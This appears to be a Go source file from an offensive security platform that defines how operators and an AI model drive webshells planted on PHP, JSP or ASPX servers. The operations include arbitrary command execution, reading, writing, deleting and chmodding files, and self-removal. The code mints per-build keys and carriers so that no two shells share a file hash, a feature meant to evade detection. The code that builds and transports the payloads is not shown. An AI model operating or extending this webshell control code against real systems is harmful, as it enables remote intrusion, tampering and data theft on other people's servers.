package webshell

// 4zrcin addition (not part of the 4zreco package): the operation vocabulary
// both shell executors speak — zrcin-node, which runs an operator's directive,
// and the harness tool the model calls. One table of operations and one result
// shape, so the two paths cannot drift apart.

import (
	"context"
	"fmt"
	"strings"
	"unicode/utf8"
)

// MaxOutput bounds the command output one operation returns. A shell is a
// remote-control channel, not a bulk channel: anything longer is cut.
const MaxOutput = 64 << 10

// Operation kinds.
const (
	OpPing   = "ping"
	OpInfo   = "info"
	OpExec   = "exec"
	OpFiles  = "files"
	OpRemove = "remove"
)

// File operations, carried in the File field of an OpFiles request.
const (
	FileList   = "list"
	FileRead   = "read"
	FileWrite  = "write"
	FileDelete = "delete"
	FileRename = "rename"
	FileMkdir  = "mkdir"
	FileChmod  = "chmod"
)

// Credential is a shell's connection material on the wire. It carries the
// plaintext key or password: it rides authenticated channels only and is never
// logged or persisted — the ledger keeps the sealed form.
type Credential struct {
	Type     string `json:"type"`
	Protocol string `json:"protocol"`
	Password string `json:"password,omitempty"`
	Key      []byte `json:"key,omitempty"`
	Carrier  string `json:"carrier,omitempty"`
}

// Op is one operation against one shell. Data is the write payload, base64 on
// the wire, so the same field carries text and binary.
type Op struct {
	Kind      string `json:"kind"`
	Command   string `json:"command,omitempty"`
	File      string `json:"file,omitempty"`
	Path      string `json:"path,omitempty"`
	Offset    int64  `json:"offset,omitempty"`
	Length    int    `json:"length,omitempty"`
	Data      []byte `json:"data,omitempty"`
	Start     bool   `json:"start,omitempty"`
	Target    string `json:"target,omitempty"`
	Mode      string `json:"mode,omitempty"`
	Recursive bool   `json:"recursive,omitempty"`
}

// Result is what an executor reports back for one Op. Only the fields of the
// operation's kind are set; a failed operation may still carry partial output.
type Result struct {
	Alive   bool            `json:"alive,omitempty"`
	Message string          `json:"message,omitempty"`
	Info    *ShellInfo      `json:"info,omitempty"`
	Output  string          `json:"output,omitempty"`
	Files   *ShellFileList  `json:"files,omitempty"`
	Chunk   *Chunk          `json:"chunk,omitempty"`
	Written *ShellFileWrite `json:"written,omitempty"`
	Removed bool            `json:"removed,omitempty"`
}

// Chunk is one read of a file. Unlike ShellFileChunk it carries its bytes on
// the wire (base64), because it crosses a process boundary before a human or
// a model sees it.
type Chunk struct {
	Path   string `json:"path"`
	Offset int64  `json:"offset"`
	Size   int64  `json:"size"`
	EOF    bool   `json:"eof"`
	Data   []byte `json:"data"`
}

// NewV2Credential mints a v2 shell: a fresh key, a fresh carrier, and the
// deployed-file text with the key baked in. Every build gets its own
// identifiers, so two shells never share a file hash.
func NewV2Credential(shellType string) (Credential, ShellPayload, error) {
	key, err := GenerateShellKey()
	if err != nil {
		return Credential{}, ShellPayload{}, err
	}
	carrier, err := GenerateShellCarrier()
	if err != nil {
		return Credential{}, ShellPayload{}, err
	}
	payload, err := BuildShellPayloadV2(shellType, key, carrier)
	if err != nil {
		return Credential{}, ShellPayload{}, err
	}
	return Credential{Type: shellType, Protocol: ShellProtocolV2, Key: key, Carrier: carrier}, payload, nil
}

// Validate refuses a credential no operation could use. Executors run it
// before the first request leaves; the platform runs it before queueing.
func (c Credential) Validate() error {
	switch c.Type {
	case "php", "jsp", "aspx":
	default:
		return fmt.Errorf("webshell 类型非法（%q）", c.Type)
	}
	switch c.Protocol {
	case ShellProtocolV2:
		if len(c.Key) != 32 {
			return fmt.Errorf("v2 webshell 密钥必须是 32 字节")
		}
		if strings.TrimSpace(c.Carrier) == "" {
			return fmt.Errorf("v2 webshell 缺少通信载体")
		}
	case ShellProtocolLegacy:
		if strings.TrimSpace(c.Password) == "" {
			return fmt.Errorf("legacy webshell 缺少连接口令")
		}
	default:
		return fmt.Errorf("webshell 协议非法（%q）", c.Protocol)
	}
	return nil
}

func (c Credential) payload() ShellPayload {
	if c.Protocol == ShellProtocolV2 {
		return ShellPayload{Type: c.Type, Protocol: ShellProtocolV2, Key: c.Key, Carrier: c.Carrier}
	}
	return ShellPayload{Type: c.Type, Protocol: ShellProtocolLegacy, Password: c.Password}
}

// Validate checks an Op before any request leaves the executor: kind and file
// operation are closed sets, and each operation's required fields are present.
func Validate(op Op) error {
	switch op.Kind {
	case OpPing, OpInfo, OpRemove:
		return nil
	case OpExec:
		if strings.TrimSpace(op.Command) == "" {
			return fmt.Errorf("command 必填")
		}
		return nil
	case OpFiles:
		if strings.TrimSpace(op.Path) == "" {
			return fmt.Errorf("path 必填")
		}
		switch op.File {
		case FileList, FileDelete, FileMkdir:
			return nil
		case FileRead:
			if op.Length < 0 || op.Offset < 0 {
				return fmt.Errorf("read 的 offset/length 不能为负")
			}
			return nil
		case FileWrite:
			if op.Offset < 0 {
				return fmt.Errorf("write 的 offset 不能为负")
			}
			return ValidateShellFileWriteChunk(len(op.Data))
		case FileRename:
			if strings.TrimSpace(op.Target) == "" {
				return fmt.Errorf("rename 需要 target")
			}
			return nil
		case FileChmod:
			if strings.TrimSpace(op.Mode) == "" {
				return fmt.Errorf("chmod 需要 mode")
			}
			return nil
		default:
			return fmt.Errorf("file 必须是 list|read|write|delete|rename|mkdir|chmod")
		}
	default:
		return fmt.Errorf("未知 shell 操作 %q", op.Kind)
	}
}

// Run executes one validated Op against one deployed shell. An error means the
// operation did not complete; the Result may still hold what the shell
// returned before failing.
func Run(ctx context.Context, c *DeepClient, shellURL string, cred Credential, op Op) (Result, error) {
	if err := cred.Validate(); err != nil {
		return Result{}, err
	}
	if err := Validate(op); err != nil {
		return Result{}, err
	}
	p := cred.payload()
	switch op.Kind {
	case OpPing:
		ok, msg := CheckShellAlive(ctx, c, shellURL, p)
		return Result{Alive: ok, Message: msg}, nil
	case OpInfo:
		if cred.Protocol != ShellProtocolV2 {
			return Result{}, fmt.Errorf("legacy 壳不支持信息查询")
		}
		info, err := QueryShellInfo(ctx, c, shellURL, p)
		if err != nil {
			return Result{}, err
		}
		return Result{Info: &info}, nil
	case OpExec:
		out, err := RunShellCommand(ctx, c, shellURL, p, op.Command)
		return Result{Output: TruncateOutput(out, MaxOutput)}, err
	case OpFiles:
		return runFiles(ctx, c, shellURL, p, op)
	case OpRemove:
		if cred.Protocol != ShellProtocolV2 {
			return Result{}, fmt.Errorf("legacy 壳无法自删除，请在目标上人工删除")
		}
		// The delete only proves the shell tried; the verify is the proof.
		out, derr := DeleteShellSelf(ctx, c, shellURL, p)
		gone, vmsg := VerifyShellRemoved(ctx, c, shellURL, p)
		res := Result{Output: out, Message: vmsg, Removed: gone}
		if !gone && derr != nil {
			return res, derr
		}
		return res, nil
	default:
		return Result{}, fmt.Errorf("未知 shell 操作 %q", op.Kind)
	}
}

func runFiles(ctx context.Context, c *DeepClient, shellURL string, p ShellPayload, op Op) (Result, error) {
	switch op.File {
	case FileList:
		fl, err := ListShellFiles(ctx, c, shellURL, p, op.Path)
		return Result{Files: fl}, err
	case FileRead:
		chunk, err := ReadShellFile(ctx, c, shellURL, p, op.Path, op.Offset, ClampShellFileReadLength(op.Length))
		if err != nil || chunk == nil {
			return Result{}, err
		}
		return Result{Chunk: &Chunk{Path: chunk.Path, Offset: chunk.Offset, Size: chunk.Size, EOF: chunk.EOF, Data: chunk.Data}}, nil
	case FileWrite:
		wr, err := WriteShellFile(ctx, c, shellURL, p, op.Path, op.Offset, op.Start, op.Data)
		return Result{Written: wr}, err
	case FileDelete:
		return Result{}, DeleteShellPath(ctx, c, shellURL, p, op.Path, op.Recursive)
	case FileRename:
		return Result{}, RenameShellPath(ctx, c, shellURL, p, op.Path, op.Target)
	case FileMkdir:
		return Result{}, MkdirShellPath(ctx, c, shellURL, p, op.Path)
	case FileChmod:
		return Result{}, ChmodShellPath(ctx, c, shellURL, p, op.Path, op.Mode)
	default:
		return Result{}, fmt.Errorf("file 必须是 list|read|write|delete|rename|mkdir|chmod")
	}
}

// TruncateOutput cuts s to at most max bytes on a rune boundary and marks the
// cut, so a reader never receives a broken character and the result still fits
// the cap it was cut to.
func TruncateOutput(s string, max int) string {
	const mark = "…(截断)"
	if len(s) <= max {
		return s
	}
	// A cap too small for the marker gets a plain cut: fitting the cap comes
	// first.
	if max < len(mark) {
		cut := max
		for cut > 0 && !utf8.RuneStart(s[cut]) {
			cut--
		}
		return s[:cut]
	}
	cut := max - len(mark)
	for cut > 0 && !utf8.RuneStart(s[cut]) {
		cut--
	}
	return s[:cut] + mark
}
